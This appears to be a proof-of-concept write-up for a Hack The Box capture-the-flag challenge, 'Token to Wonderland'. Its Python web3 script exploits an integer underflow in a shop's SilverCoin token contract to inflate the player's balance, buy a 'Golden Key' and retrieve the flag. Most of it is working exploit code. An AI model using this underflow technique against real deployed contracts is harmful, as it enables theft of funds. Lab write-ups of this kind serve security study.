# POC :  Token to Wonderland

## Prerequisites
- Python 3 with `web3` and `eth_account`
- Challenge running at `http://154.57.164.80:31208`

## Steps
```bash
# 1. Get credentials
curl -s http://154.57.164.80:31208/connection_info > conn.json

# 2. Run solver
python3 solve.py   # see below
```

## solve.py (key parts)
```python
from web3 import Web3
from eth_account import Account
import json

RPC = "http://154.57.164.80:31208/rpc"
conn = json.load(open("conn.json"))
w3 = Web3(Web3.HTTPProvider(RPC))
acct = Account.from_key(conn["PrivateKey"])
PLAYER = Web3.to_checksum_address(conn["Address"])
SHOP = Web3.to_checksum_address(conn["TargetAddress"])
MAX = 2**256 - 1

# SilverCoin address from Shop storage slot 1
sc = Web3.to_checksum_address("0x" + w3.eth.get_storage_at(SHOP, 1)[-20:].hex())

# approve shop with max allowance
silver = w3.eth.contract(address=sc, abi=SILVER_ABI)
shop = w3.eth.contract(address=SHOP, abi=SHOP_ABI)

def send(fn_tx):
    tx = fn_tx.build_transaction({"from": PLAYER})
    tx["nonce"] = w3.eth.get_transaction_count(PLAYER)
    tx["maxFeePerGas"] = w3.eth.gas_price
    tx["maxPriorityFeePerGas"] = 0
    tx["gas"] = 300000
    tx["chainId"] = w3.eth.chain_id
    signed = acct.sign_transaction(tx)
    h = w3.eth.send_raw_transaction(signed.raw_transaction)
    return w3.eth.wait_for_transaction_receipt(h)

send(silver.functions.approve(SHOP, MAX))
send(silver.functions.transfer(SHOP, 200))   # balance underflow -> ~2^256
send(shop.functions.buyItem(2))              # Golden Key

assert shop.functions.viewItem(2).call()[2] == PLAYER
print("solved")
```

## Result
```
$ curl -s http://154.57.164.80:31208/flag
HTB{und32f10w_70_937_7h3_k3y}
```
